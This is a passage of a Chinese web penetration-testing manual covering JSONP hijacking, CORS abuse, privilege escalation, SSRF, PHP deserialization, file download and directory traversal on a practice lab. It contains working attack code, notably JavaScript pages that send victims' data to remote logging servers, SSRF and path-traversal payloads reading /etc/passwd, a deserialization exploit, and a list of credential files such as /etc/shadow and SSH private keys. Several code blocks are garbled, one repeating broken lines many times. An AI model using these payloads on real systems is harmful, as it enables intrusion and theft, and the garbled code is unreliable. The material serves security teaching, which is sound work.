    /alert(v.name);
    var xmlhttp = new XMLHttpRequest();
    var url = "http://192.168.0.121/1.php?file=" + JSON.stringify(data);
    xmlhttp.open("GET",url, true);
    xmlhttp.send();
}
</script>
<script src="http://www.exp01.com/json.php?callback=test"></script> 
```

```html
</head> <body> </body> </html> 
```

当受害人登入网站之后 访问这个页面时，会自动把接口 user.php 的敏感信息发送到远程服务器上，如果 获取到信息就会在远程服务器上生成 json.txt。 

# 8.6. jsonp 防御方案

json正确的 http头输出尽量避免跨域的数据传输，对于同域的数据传输使用 xmlhttp的方式作为数 据获取的方式，依赖于 javascript在浏览器域里的安全性保护数据，如果是跨域的数据传输，必须要对敏 感的数据获取做权限认证。 

# 9. CORS跨域资源共享漏洞

# 9.1. cors 跨域资源共享

跨域资源共享(CORS)是一种放宽同源策略的机制，它允许浏览器向跨源服务器，发出 XMLHttpRequest请求， 从而克服了 AJAX只能同源使用的限制，以使不同的网站可以跨域获取数据。 

我们先来简单分析一下 CORS跨域获取资源的过程： 

CORS定义了两种跨域请求：简单请求 和 非简单请求。简单跨域请求就是使用设定的请求方式请求数据， 而非简单跨域请求则是在使用设定的请求方式请求数据之前，先发送一个 OPTIONS预检请求，验证请求源 是否为服务端允许源。只有"预检"通过后才会再发送一次请求用于数据传输。 

当我们需要发送一个跨域请求的时候，浏览器会首先检查这个请求，如果它是简单跨域请求，浏览器就会 立刻发送这个请求。如果它是非简单跨域请求，这时候浏览器不会马上发送这个请求，而是有一个跟服务 器预检验证的过程。 

CORS运行机制： 

在浏览器进行请求时，自动在请求头中添加 Origin字段， 

服务端通过验证 Origin字段来判断请求是否被允许，从而实现浏览器进行跨源访问 

CORS 漏洞： 

浏览器自动在 Http 请求头加上 Origin字段，服务器通过判断 Origin字段的值来判断 请求是否可以读取 

本站资源。 

# 跨域的字典解释

Access-Control-Allow-Origin：该字段是必须的。它的值要么是请求时 Origin 字段的值，要么是一 个*，表示接受任意域名的请求。 

Access-Control-Allow-Credentials：该字段可选。它的值是一个布尔值，表示是否允许发送 Cookie。 默认情况下，Cookie 不包括在 CORS 请求之中。当设置为 true 时，即表示服务器明确许可，Cookie可以包 含在请求中，一起发给服务器。这个值也只能设为true，如果服务器不要浏览器发送Cookie，删除该字段 即可 

Access-Control-Expose-Headers ： 该 字 段 可 选 。 CORS 请 求 时 ， XMLHttpRequest 对 象 的 getResponseHeader()方法只能拿到 6 个基本字段：Cache-Control、Content-Language、Content-Type、 Expires、Last-Modified、Pragma。如果想拿到其他字段，就必须在 Access-Control-Expose-Headers 里 面指定。 

# 9.2. CORS 漏洞解析

访问这页面查看网络 Access-Control-Allow-Origin 设置为* 所有域名可以请求本站资源 

![](image_渗透测试手册WEB安全漏洞/409f79ee41bf9160cc8ff3e3c77b569a5da1093c841d64dab8f9ea997ec3ac97.jpg)


![](image_渗透测试手册WEB安全漏洞/52021c3ad352bf573a6f405d4e8a8428d60d3a1a2c21bc5a4a7ddb9270d91277.jpg)


Access-Control-Allow-Credentials: true 这个是的时候可以允许带有 cookie 访问 

# 9.3. cors 跨域资源漏洞攻击

<!DOCTYPE html> <html lang $=$ "en"> <head> 

<meta charset="UTF-8"> <title>Cors</title> </head> <body> <script> function corps() { var xhr $=$ new XMLHttpRequest(); xhr.onreadystatechange $=$ function(){ if(xhr.ready $\equiv = 4$ { alert(xhr_responseText); } //xhr. $=$ twwithCredentials rue; xhr.open("GET",'http://www.exp03.com/csrf/userinfo.php'); xhr.send(); } corps(); </script> </body> </html> 

把构造好的恶意代码搭建在远程服务上，让受害者进行访问，即可获取受害者的敏感信息。 

# 9.4. CORS 跨域资源共享攻击利用

首先在远程服务器上准备记录代码 

```php
<?php
$data = $_POST['moon'];
if($data) {
$myfile = fopen("data.html","w");
fwrite($_myfile, $_data);
fclose($_myfile);
}
构造恶意代码
</head>
<body>
<script>
function corps() {
var xhr = new XMLHttpRequest();
} 
```

```javascript
var xhr1 = new XMLHttpRequest();  
xhr.onreadystatechange = function() {  
    if(xhr.ready == 4) {  
        alert(xhr_responseText)  
        var data = xhr_responseText;  
        xhr1.open("POST", "http://www.exp04.com/moon.php", true);  
        xhr1.setRequestHeader("Content-type", "application/x-www-form-xml-encoded");  
        alert(data);  
        xhr1.send("moon="+escape(data));  
        // body = document.getElementsByTagName('body')  
        // body[0].innerHTML = xhr-responseText;  
    }  
}  
//xhr.withCredentials = true;  
xhr.open("GET", 'http://www.exp03.com/csrf/userinfo.php');  
xhr.send();  
}  
cors();  
</script> 
```

当受害者浏览器此页面时，就会访问敏感信息，会把敏感信息发送到远程服务器上。 


>此电脑>本地磁盘(D:）>phpstudypro>www>www.exp04.com


![](image_渗透测试手册WEB安全漏洞/9c2dfb8fbfb66ead079a63e819465be0237f85796ead1c7c6ae9b2828af72ac1.jpg)


```txt
data.html - 记事本文件(E) 编辑(E) 格式(O) 查看(V) 帮助(H) 
```

{"username":"Vulkey_Chen","mobilephone":"13188888888","email":"admin@gh0st \u534e\u4eba\u6c11\u5171\u548c\u56fd","sex":"Cool Man"} 

# 9.5. 防御方案

1.不要配置"Access-Control-Allow-Origin" 为通配符“*”,而且更重要的是，要严格效验来自请求数据 包中的"Origin" 的值。当收到跨域请求的时候，要检查"Origin" 的值是否是一个可信的源， 还要检查是 否为 null 

2.避免使用"Access-Control-Allow-Credentials: true" 

3.减少 Access-Control- Allow-Methods 所允许的方法 

# 10. 越权漏洞

# 10.1. 越权漏洞描述

越权访问（BrokenAccessControl，简称 BAC）是 Web应用程序中一种常见的漏洞，由于其存在范围广、 危害大，被 OWASP列为 Web应用十大安全隐患的第二名。 

该漏洞是指应用在检查授权时存在纰漏，使得攻击者在获得低权限用户账户后，利用一些方式绕过权限检 查，访问或者操作其他用户或者更高权限。越权漏洞的成因主要是因为开发人员在对数据进行增、删、改、 查询时对客户端请求的数据过分相信而遗漏了权限的判定，一旦权限验证不充分，就易致越权漏洞。 

# 10.2. 越权漏洞的分类

# 10.2.1. 平行越权（水平越权）

水平越权:指相同权限下不同的用户可以互相访问 

登录普通账号，修改查询的 id或者用户。 

![](image_渗透测试手册WEB安全漏洞/750135fbc0604387aa1fbc1293a04be41e7eba3a450672ff55fc90c82246e2e9.jpg)


# 10.2.2. 水平越权代码分析

username传入在此之前没有任何验证，传入参数拼接到数据库查询了。没有进行验证权限验证。 

![](image_渗透测试手册WEB安全漏洞/b7883a59ca52e34a488baa47e5e05b5cb87761238353decf45a05d7a8b6140b0.jpg)


# 10.3. 垂直越权漏洞

垂直越权是不同级别之间或不同角色之间的越权，一般是低权限用户往高权限越权。 

# 10.3.1. 垂直越权漏洞利用

准备两个不同权限的账号 分别登录同一个网站，查看低权限的缺少高权限那些模块，抓取高权限的的模块 请求参数，再切换低权限用户再进行提交。 

管理员 admin 123456 普通用户 pikachu 000000 

管理员权限 

![](image_渗透测试手册WEB安全漏洞/80a9dcc295d44fefe91c35041a701411c6618e998be49d68c3e4b0ce838a74d3.jpg)


普通权限 

# u漏洞练习平台pika~pika~

<table><tr><td colspan="5">Over Permission &gt; op2 user</td></tr><tr><td colspan="5">欢迎来到后台管理中心,您只有查看权限!退出登录</td></tr><tr><td>用名</td><td>性别</td><td>手机</td><td>邮箱</td><td>地址</td></tr><tr><td>vince</td><td>222</td><td>222</td><td>222</td><td>22</td></tr><tr><td>allen</td><td>boy</td><td>13676767767</td><td>allen@pikachu.com</td><td>nba 76</td></tr><tr><td>kobe</td><td>boy</td><td>15988767673</td><td>kobe@pikachu.com</td><td>nba lakes</td></tr><tr><td>grady</td><td>boy</td><td>13676765545</td><td>grady@pikachu.com</td><td>nba hs</td></tr><tr><td>kevin</td><td>boy</td><td>13677676754</td><td>kevin@pikachu.com</td><td>Oklahoma City Thunder</td></tr><tr><td>lucy</td><td>girl</td><td>12345678922</td><td>lucy@pikachu.com</td><td>usa</td></tr><tr><td>lill</td><td>girl</td><td>18656565545</td><td>lill@pikachu.com</td><td>usa</td></tr></table>

# 漏洞练习平台pika-pika~

![](image_渗透测试手册WEB安全漏洞/63dce1409d89a3d13135111afb6be0007f46c366587ac474714e38e9f23f61c8.jpg)


把 admin cookie 替换成 pikachu 的 cookie 

![](image_渗透测试手册WEB安全漏洞/3d5fffd6d8c4039caeb62272ecce354c9d0d807d9dc04705e09251791a58aa3a.jpg)


把原来 admin 的 cookie 替换成 pikachu 用户的 cookie 

![](image_渗透测试手册WEB安全漏洞/d566b9a11f6ede44eb333f213019ee44dd185b37c6f7b79f45fe784072e1a5c8.jpg)


越权成功，将会添加一个 moonsec用户 

# 10.3.2. 垂直越权代码分析

登录账号和密码，在数据库中，返回 level 如果等于1 跳转管理员页面 

```php
<html="};
ifisset($Post['submit'])){if($POST['username']!=null && $POST['password']!=null){$username=escape($link, $POST['username']);
$password=escape($link, $POST['password']);
$query="select * from users where username ='$username' and password=md5 ($password)";
$result=execute($link, $query);
if(mysqli_num_rows($result)=1){
$sql=mysql_fetchAssoc($result);
if($data['level']!=1){//如果级别是1，进入admin.php$
$_SESSION['op2']['username']=$username;
$_SESSION['op2']['password']=sha1 Md5 ($password));
$_SESSION['op2']['level']=1;
header("location:op2_admin.php");
}
if($data['level']!=2){//如果级别是2，进入user.php
$_SESSION['op2']['username']=$username;
$_SESSION['op2']['password']=sha1 Md5 ($password));
$_SESSION['op2']['level']=2;
header("location:op2_user.php");
}
else{
//查询不到，登录失败
<html.="<p>登录失败，请重新登录</p>";
} 
```

如果等于 2就进行用户页面。 

```txt
$link=connect(); //判断是否登录,没有登录不能访问
//这里只是验证了登录状态,并没有验证级别,所以存在越权问题。
if(!check_op2_login($link)){ header("location:op2_login.php"); exit(); }
ifisset($$_POST['submit'])){ if($$_POST['username']!=null && $$_POST['password']!=null){//用户名密码必填 $+_getdata=escape($link, $_POST);//转义 $query="insert into memberusername,pw,sex,phonenum@email,address" values{'$_getdata['username'], md5{'$_getdata['password']}','$_GET data['sex'],{'$_getdata['phonenum']}','$_GET data['email'],{'$_getdata['address']}"; $result=execute($link, $query); if(mysqliDSPed rows($link)=1)//判断是否插入 header("location:op2_admin.php"); }else { $htm1.="<p>修改失败,请检查下数据库是不是还是活着的</p>"; }
}
ifisset($$_GET['logout']) && $$_GET['logout'] == 1){ session unset(); sessiondestroy(); setcookie session_name(), 'time()-3600,'/'); header("location:op2_login.php"); } 
```

在 op2_admin_edit.php源码中，只是判断是否登录，并没有对用户权限进行验证，只要是登录就能往下操 作，这个页面的添加账号信息。所以登录的任何用户只要提交参数即可创建用户。 

# 10.4. 越权漏洞修复方案

1、基础安全架构，完善用户权限体系。要知道哪些数据对于哪些用户，哪些数据不应该由哪些用户操作； 

2、鉴权，服务端对请求的数据和当前用户身份做校验； 

3、不要直接使用对象的实名或关键字。 

4、对于可控参数进行严格的检查与过滤！ 

# 11. SSRF 漏洞

# 11.1. SSRF 漏洞描述

SSRF (Server-Side Request Forgery,服务器端请求伪造)是一种由攻击者构造请求，由服务端发起请求的 安全漏洞。一般情况下，SSRF 攻击的目标是外网无法访问的内部系统(正因为请求是由服务端发起的，所 以服务端能请求到与自身相连而与外网隔离的内部系统)。 

# 11.2. SSRF 漏洞原理

SSRF的形成大多是由于服务端提供了从其他服务器应用获取数据的功能且没有对目标地址做过滤与限制。 例如，黑客操作服务端从指定 URL地址获取网页文本内容，加载指定地址的图片等，利用的是服务端的请 求伪造。SSRF利用存在缺陷的Web 应用作为代理攻击远程和本地的服务器。 

主要攻击方式如下所示。 

对外网、服务器所在内网、本地进行端口扫描，获取一些服务的 banner信息。 

攻击运行在内网或本地的应用程序。 

对内网 Web应用进行指纹识别，识别企业内部的资产信息。 

攻击内外网的 Web应用，主要是使用 HTTP GET请求就可以实现的攻击(比如 struts2、SQli等)。 

利用 file协议读取本地文件等。 

# 11.3. SSRF 漏洞代码分析

url没有任何过滤传入，php中的 curl 是http请求能访问远程页面。 

```txt
$FILEDIR = $SERVER['PHP_SELF'];
$RD = explode('/', $FILEDIR)[1];
$PIKA_ROOT_DIR = ".../...";
include_once $PIKA_ROOT_DIR.'header.php';
//payload:
//file:///etc/passwd 读取文件
//http://192.168.1.15:22 根据banner返回,错误提示,时间延迟扫描端口
if (isset($_GET['url']) && $_GET['url'] != null) {
//接收前端URL没问题,但是要做好过滤,如果不做过滤,就会导致SSRF
$URL = $_GET['url'];
$CH = curl_init($_URL);
curl_setopt($_CH, CURLOPTHEADER, FALSE);
curl_setopt($_CH, CURLOPT_SSL_VERIFYPEER, FALSE);
$RES = curl_exec($_CH);
curl_close($_CH);
}
//sslf的回是:前端传进来的url被后台使用curl_exec()进行了请求,然后将请求的结果又返回给了前端。
//除了http/https外,curl还支持一些其他的协议curl --version 可以查看其支持的协议,telnet
//curl支持很多协议,有FTP, FTPS, HTTP, HTTPS, GOPHER, TELNET, DICT, FILE以及LDAP
echo $_RES;
}
}
?> 
```

# 11.4. SSRF 漏洞攻击

SSRF支持很多协议所以漏洞利用的方法有挺多的 

1.http 协议 

能进行内网端口探测-可以通过返回的时间和长度判断端口的开放。 

![](image_渗透测试手册WEB安全漏洞/19a77d0d044433bb0575a1887f4b50ba341a4dfa5b90bfb9fbbac5152b6cca37.jpg)


根据 baner的信息获取内网 

![](image_渗透测试手册WEB安全漏洞/c3cc798f924de65b9785f388ffdb07499b5f7fbeb06a406b0029e1d44ddbdada.jpg)


# 2.file 协议读取文件

http://192.168.0.103/06/vul/ssrf/ssrf_curl.php?url=file:///etc/passwd 

![](image_渗透测试手册WEB安全漏洞/38c508d313d5482faad070786292b8b79297eaa4d4d43c830b1f9c1398a475ca.jpg)


# 3.dict 协议内网扫描

能进行内网端口的探测-可以探测到具体的版本号等等信息。 

http://192.168.0.103/06/vul/ssrf/ssrf_curl.php?url=dict://127.0.0.1:3306 

![](image_渗透测试手册WEB安全漏洞/45d53a4186d69fcd28c5a1b3e223f10e76f20c9596b9796aed5940860296bd8c.jpg)


# 11.5. SSRF 支持的协议

ftp   
ssf. php?url $\equiv$ ftp://evil.com:12345/TEST   
file:/   
ssf. php?url $\equiv$ file:////etc/password   
Dict://   
dict://<user-auth>@<host>:<port>/d:<word>   
ssf. php?url $\equiv$ dict://attacker:11111/   
SFTP://   
ssf. php?url $=$ sftp://example.com:11111/   
TFTP://   
ssf. php?url $\equiv$ tftp://example.com:12346/TESTUDPPACKET   
LDAP://   
ssf. php?url $\equiv$ ldap://localhost:11211/%0astats%0aquit   
Gopher://   
ssf. php?url $\equiv$ gopher://127.0.0.1:3306 

# 11.6. SSRF 漏洞防御方案

1.禁止跳转 

2.过滤返回信息，验证远程服务器对请求的响应是比较容易的方法。如果 web 应用是去获取某一种类型的 文件。那么在把返回结果展示给用户之前先验证返回的信息是否符合标准。 

3.禁用不需要的协议，仅仅允许 http 和 https 请求。可以防止类似于 file://, gopher://, ftp:// 等引 起的问题 

4.设置 URL 白名单或者限制内网 IP（使用 gethostbyname()判断是否为内网 IP） 

5.限制请求的端口为 http 常用的端口，比如 80、443、8080、8090 

6.统一错误信息，避免用户可以根据错误信息来判断远端服务器的端口状态。 

# 12. 反序列化漏洞

反序列化又叫对象注入，序列化在内部没有漏洞，漏洞产生是应该程序在处理对象、魔术函数以及序列化 相关的问题导致的 当传给 unserialize()的参数可控时，那么用户就可以注入 payload,进行反序列化的时 候就可能触发对象中的一些魔术方法。 

# 12.1. 序列化与反序列化

序列化 serialize 

对象的状态信息转换为可以存储或传输的形式的过程 在序列化期间，对象将当前的状态写入到临时 或持久性的存储区，将状态信息保存为字符串。 

反序列化 unserialize 

将序列化后的字符串还原成对象。 

# 12.2. 序列化

```php
<?php
class S{
    var $test = "pikachu";
    function __construct(){
        echo $this->test;
    }
}
$c = new S();
echo serialize($c);
0:1:"S":1:{s:4:"test";s:7:"pikachu";}代表依次的含义 
```

O:代表 object 

1:代表对象名字长度为一个字符 

S:对象的名称 

1:代表对象里面有一个变量 

s:数据类型(string) 

4:变量名称的长度 

test:变量名称 

s:数据类型 

7:变量值的长度 

pikachu:变量值 

序列化也会把变量的属性存储到字符串里 

<table><tr><td>属性</td><td>符号</td></tr><tr><td>public</td><td>直接变量名反序列化出来</td></tr><tr><td>private</td><td>\x00 类名\x00 变量名</td></tr><tr><td>protected</td><td>\00*\00 变量名</td></tr></table>

var 默认就是 public 属性，private 是 $\phantom { - } \phantom { - } \times 0 0$ 类名 $\phantom { - } \phantom { - } \times 0 0$ 变量名 在网页是不显示的， 

protected $\lvert 0 0 \ast \backslash 0 0$ 变量名在网页上也是显示不出来符号的。默认是空白。 

（大写 S）表示 protected 的字符串 

```php
<?php   
class C1{ public $public = "public"; private $private="private"; Protected $Protected="Protected";   
}   
$c = new C1();   
echo serialize($c); 
```

![](image_渗透测试手册WEB安全漏洞/8902628d39db9769dcba5dc92d292b6b5dfa1515938f91a2905ef6a076876532.jpg)


网页上不会现实属性的空白符号的。 

```php
<?php   
class C1{ public $public = "public"; private $private="private"; Protected $Protected="Protected";   
}   
$c = new C1(); echo serialize($c); file_put_contents('ser.txt', serialize($c));   
ultraedit 
```

把序列化后的结果保存到 ser.txt使用编辑器可以看到属性的空白符号用.代替 

```txt
0123456789a b cdef   
0000000h:4F 3A 32 3A 22 43 31 22 3A 33 3A 7B 73 3A 36 3A ; 0:2:"C1":3; [s:6]:   
0000010h:22 70 75 62 6C 69 63 22 3B 73 3A 36 3A 22 70 75 ; "public";s:6:"pu   
0000020h:62 6C 69 63 22 3B 73 3A 31 31 3A 22 00 43 31 00 ; blic";s:11{".C1.   
0000030h:70 72 69 76 61 74 65 22 3B 73 3A 37 3A 22 70 72 ; private";s:7:"pr   
0000040h:69 76 61 74 65 22 3B 73 3A 31 32 3A 22 00 2A 00 ; ivate";s:12:".*   
0000050h:50 72 6F 74 65 63 74 65 64 22 3B 73 3A 39 3A 22 ; Protected";s:9:"   
0000060h:50726F746563746564223B7D ; Protected};}   
不同类型的字母   
a - array   
b - boolean   
d - double   
i - integer   
o - common object   
r - reference   
s - string   
C - custom object   
O - class 
```

```txt
N - null  
R - pointer reference  
U - unicode string 
```

# 12.3. 反序列化

反序列化的数据本质上来说是没有危害的，用户可控数据进行反序列化是存在危害的，反序列化的危害， 关键还是在于可控或不可控。 

```txt
代码
<?php
class S{
    var $test = "pikachu";
    function __construct(){
        echo $this->test;
    }
}
$c = new S();
echo serialize($c); 
```

反序列化后，如果$test 可控 类在实例化的时，值会传入$this->test 因为是 echo内容是直接输出会造 成 xss漏洞。 

```php
生成 payload 代码
<?php
class S{
    var $test = "<script>alert(1);</script>";
    function __construct(){
        echo $this->test;
    }
}
$c = new S();
echo serialize($c); 
```

序列化后的结果 

```html
0:1:"S":1:{s:4:"test";s:26:"<script>alert(1);</script>");}反序列化<?php 
```

```javascript
class S{ var $test = "pikachu"; function __construct(){ echo $this->test; } } $c = new S(); $u=unserialize($_GET['url']); echo $u->test; 
```

www.exp04.com显示 

1 

确定 

# 12.4. 反序列化里的魔法函数

_construct() 当一个对象创建时被调用 

_destruct() 当一个对象销毁前被调用 

__sleep() 在对象被序列化前被调用 

_wakeup 将在反序列化之后立即被调用 

__toString 当一个对象被当做字符串使用时被调用 

__get(),__set() 当调用或设置一个类及其父类方法中未定义的属性时 

__invoke() 调用函数的方式调用一个对象时的回应方法 

_call 和 __callStatic前者是调用类不存在的方法时执行，而后者是调用类不存在的静态方式方法时执 行。 

# 12.5. 魔术方法实例

<?php 

```javascript
class Str3am{ public \\(var1 = 'abc'; public \\)var2 \(=\) '123'; public function echoP(){ echo \\(this->var1.'<br>'； } public function _construct(){ echo "construct"; } public function _destruct(){ echo "destruct"; } public function __toString(){ return "\_toString"; } public function sleep(){ echo "sleep"; //注意返回带类中所有变量名称的数组 return array('var1'，'var2'); } public function _wakeup(){ echo " wakeup"; } 
```

// 创建对象，输出__construct 

$obj = new Str3am(); 

// 调用 echoP 方法 

$obj->echoP(); 

// 把类当做字符串输出，输出__toString 

```txt
echo $obj;
// 序列化对象,输出_sleep
$s = serialize($obj);
// 0:6:"Str3am":2:{s:4:"var1";s:3:"abc";s:4:"var2";s:3:"123};
echo $s.<br');
// 反序列对象,输出_wakeup
unserialize($s);
// 脚本结束,对象被销毁,输出两个 destruct,还有一个是 unserialize 恢复的对象 ?
?> 
```

# 12.6. 反序列化漏洞案例测试

```php
<?php
class SoFun {
protected $file='index.php';
function __destruct(){
if(!empty($this->file)) {
if(strchr($this->file, '\\"') === false && strchr($this->file, '/') === false)
show_source(dirname ($FILE).'/'.$this->file);
}
else{
die('Wrong filename');
}
}
function __wakeup(){
$this->file='index.php';
}
public function __ToString(){
return '';
}
}
}
if (!isset($$_GET['file'])) {
show_source('index.php');
}
} else {
$file=base64decode($$_GET['file']);
} else {
$file=base64decode($$_GET['file']);
} else
$FILE=base64decode($$_GET['file']);
} else
$FILE=base64decode($$_GET['file']);
} else
$FILE=base64decode($$_GET['file']);
} else
$FILE=base64decode($$_GET['file']);
} else
$FILE=base64decode($$_GET['file']);
} else
$FILE=base64decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_get['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
}
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$FILE=base65decode($$_GET['file']);
} else
$(?>php)
protected $file='index.php';
function __destruct(){
if(!empty($this->file)) {
if(strchr($this->file, '\\"') === false && strchr($this->file, '/') === false)
show_source(dirname ($FILE).'/'.$this->file);
}
} else {
die('Wrong filename');
}
}
function __wakeup(){
$this->file='index.php';
}
public function __toString(){
return '';
};
}
} 
```

```txt
echo unserialize(\(file);   
}   
?> 
```

代码的目的是要读取同目录下的 flag.php。需要再反序列化的时读取 flag.php 把内容显示出来， show_source 能够读取源码的内容，所以要利用这个 show_source(dirname (__FILE__).'/'. $\$ 8$ this ->file); 这段代码读取 flag.php 

经过 unserialize 反序列化的代码首先会 触发__wakeup 函数，所以首先要绕过__wakeup 函数，在上述的 内容里面__wakeup的个数大于实际个数会进行绕过。 

_destruct 当一个对象在销毁前调用，所以在最后结束是调用这个函数， 

if(strchr($this-> file, $\scriptstyle \bigwedge ^ { \prime \prime } ) = =$ false && strchr($this->file, '/') $= = =$ false) 传的字符串如果不存 在\ 或者/ 的字符时，执行 show_source(dirname (__FILE__).'/'. $\ S$ this $- >$ file); 显示源代码。 


生成序列化 EXP


<?php   
class SoFun { protected $\$ file='flag.php'; function __destruct(){ if(!empty( $this->file)){ if(strchr($ this->file, "\\"))===false && strchr( $this->file, '/')===false) show_source(dirname ($ _FILE).'/'.\(this->file); }else{ die('Wrong filename.') } } }   
}   
\)\$C1= new SoFun(); $data=serialize($ C1); echo \)data;   
echo base64_encode(\(data);   
?> 

![](image_渗透测试手册WEB安全漏洞/6d10c278450e2858e2f5363014a2a44022a901d849f62358e4e60c1f42767461.jpg)


绕__wakeup函数 把 1改成 2 个数大于实际个数 

<?php 

$data='O:5:"SoFun":2:{S:7:"\00*\00file";s:8:"flag.php";}'; 

echo base64_encode($data); 

?> 

S大写的是表示 Protected的属性的字符串 

Tzo1OiJTb0Z1biI6Mjp7Uzo3OiJcMDAqXDAwZmlsZSI7czo4OiJmbGFnLnBocCI7fQ== 

![](image_渗透测试手册WEB安全漏洞/6babf9791d5fbb5fa9353d7eb606f76fe48cd0c45cdf96176fb232be5d8e337f.jpg)


# 12.7. 反序列化漏洞防御

和大多数漏洞一样，反序列化的问题也是用户参数的控制问题引起的，所以好的预防措施就是不要把用户 的输入或者是用户可控的参数直接放进反序列化的操作中去。 

# 13. 任意文件读取与下载漏洞

# 13.1. 任意文件读取与下载漏洞描述

任意文件读取与下载又名不安全的文件下载，一些网站的业务需要，可能提供文件查看或下载的功能， 如果对用户查看或下载的文件不做限制，就能够查看或下载任意的文件，可以是源文件，敏感文件等等。 

通过任意文件下载，可以下载服务器的任意文件，web 业务的代码，服务器和系统的具体配置信息， 也可以下载数据库的配置信息，以及对内网的信息探测等等 

# 13.2. 任意文件读取与下载代码分析

传入的文件名没有任何过滤，接着判断文件是否存在，存在设置文件头下载。 

循环读取文件下载。 

```txt
$PIKA_ROOT_DIR = ".../";
include_once $PIKA_ROOT_DIR."inc/function.php";
header("Content-type:text/html; charset=UTF-8");
// $file_name="cookie.jpg";
$file_path="download/{$_GET['filename']};
//用以解决中文不能显示出来的问题
$file_path=iconv("utf-8","gb2312",$file_path);
//首先要判断给定的文件存在与否
if(!file_exists($file_path)){skip("你要下载的文件不存在，请重新下载','unsafe_down.php");
return;
}
$fp=fopen($file_path,"rb");
$file_size=DBuffer;
//下载文件需要用到的头
obClean();//输出前一定要clean一下，否则图片打不开
Header("Content-type: application/occtet-stream");
Header("Accept-Ranges: bytes");
Header("Accept-Length:$file_size");
Header("Content-Disposition: attachment; filename".basename($file_path));
$buffer=1024;
$file_count=0;
//向浏览器返回数据
//循环读取文件流,然后返回到浏览器feof确认是否到EOF
while(!feof($fp)&&$file_count<$file_size){
file_con=fread($fp,&buffer);
file_count++;
echo $file_con;
}
fclose($fp);
?> 
```

# 13.3. 任意文件读取与下载攻击

通过文件下载，可以下载操作系统的敏感文件。如/etc/passwd文件 

192.168.0.103/06/vul/unsafedownload/execdownload.php?filename=../../../../../../../etc/passw 

d 

![](image_渗透测试手册WEB安全漏洞/613917090e44795ce9af1cac3b24c08b7145c9abfefd0370211ad4a6e343fef7.jpg)


读取网站配置文件获取数据配置信息。 

![](image_渗透测试手册WEB安全漏洞/b0fdab471729e2d65cc0a4eb032809368d90a15e78b702f660ab3a66b8330f56.jpg)


# 13.4. 常见的敏感文件

# windows 操作系统

C:\boot.ini //查看系统版本 

C:\Windows\System32\inetsrv\MetaBase.xml //IIS 配置文件 

C:\Windows\repair\sam //存储系统初次安装的密码 

C:\Program Files\mysql\my.ini //Mysql 配置 

C:\Program Files\mysql\data\mysql\user.MYD //Mysql root 

C:\Windows\php.ini //php 配置信息 

C:\Windows\my.ini //Mysql 配置信息 

# Linux系统常用系数

/etc/passwd 

/etc/shadow 

/etc/hosts 

/root/.bash_history //root 的 bash 历史记录 

/root/.ssh/authorized_keys 

/root/.mysql_history //mysql 的 bash 历史记录 

/root/.wget-hsts 

/opt/nginx/conf/nginx.conf //nginx 的配置文件 

/var/www/html/index.html 

```txt
/etc/my.cnf  
/etc/httpd/conf/httpd.conf //httpd的配置文件  
/proc/self/fd/fd[0-9]*(文件标识符)  
/proc/mounts  
/porc(config.gz  
/proc/schedDebug//提供cpu上正在运行的进程信息，可以获得进程的pid号，可以配合后面需要pid的利用  
/proc/mounts//挂载的文件系统列表  
/proc/net/arp//arp表，可以获得内网其他机器的地址  
/proc/net/route//路由表信息  
/proc/net/tcp and /proc/net/udp//活动连接的信息  
/proc/net/fib_trie//路由缓存  
/proc/version//内核版本  
/proc/[PID]/cmdline//可能包含有用的路径信息  
/proc/[PID]/environ//程序运行的环境变量信息，可以用来包含getshell  
/proc/[PID]/cwd //当前进程的工作目录  
/proc/[PID]/fd/[#]//访问file descriptors，某写情况可以读取到进程正在使用的文件，比如access.log  
#ssh  
/root/.ssh/id_rsa  
/root/.ssh/id_rsa.pub  
/root/.ssh/authorized_keys  
/etc/ssh/sshd_config  
/var/log/secure  
/etc/sysconfig/network-scripts/ifcfg-eth0  
/etc/syscomfig/network-scripts/ifcfg-eth1 
```

# 13.5. 任意文件读取与下载防御

过滤点(.)使用户在 url中不能回溯上级目录 

正则严格判断用户输入参数的格式 

php.ini 配置 open_basedir 限定文件访问范围 

# 14. 目录遍历漏洞

# 14.1. 目录遍历漏洞描述

在 web功能设计中，很多时候我们会要将需要访问的文件定义成变量，从而让前端的功能变的更加灵 活。 当用户发起一个前端的请求时，便会将请求的这个文件的值(比如文件名称)传递到后台，后台再执行 其对应的文件。 在这个过程中，如果后台没有对前端传进来的值进行严格的安全考虑，则攻击者可能会通 过“../”这样的手段让后台打开或者执行一些其他的文件。 从而导致后台服务器上其他目录的文件结果 被遍历出来，形成目录遍历漏洞。 

# 14.2. 目录遍历代码分析

path可控 传入 scandir函数再进行输出，会造成目录遍历漏洞 

```txt
<?php 
```

```txt
$dir_path=$_REQUEST['path']; 
```

```txt
$filename=scandin($dir_path); 
```

```txt
var_dump(\$filename); 
```

```txt
?> 
```

# 14.3. WEB 目录遍历攻击

目录遍历可以输入../返回上级目录 /遍历根目录 ./当前目录 c:\访问 c盘 

~/ 当前用户目录。 

遍历网站或系统结构，寻找敏感文件，配合其他漏洞造成严重的安全隐患。 

# 14.4. 中间件目录遍历攻击

中间件如果设置不当的时，也会造成目录遍历，如 apache ngnix iis 目录浏览，均可造成目录遍历，但是 这种目录遍历，只能遍历网站根目录，除非有特殊设置。 

通过遍历目录或文件，寻找敏感文件，如 session登录验证文件，数据库备份等。 

对网站构成重大安全隐患。 

![](image_渗透测试手册WEB安全漏洞/6595c43837d33d6afec5eaebdaeba10df67e8336ef500e6f030169a22176cb84.jpg)


# Index of /06/vul/dir

![](image_渗透测试手册WEB安全漏洞/ea5cb809fa0731560164f7ee9b9ffb63321200f7bb865edc495b8705f06e9dc3.jpg)


Apache/2.4.18 (Ubuntu) Server at 192.168.0.103 Port 80 

# 14.5. 目录遍历防御方案

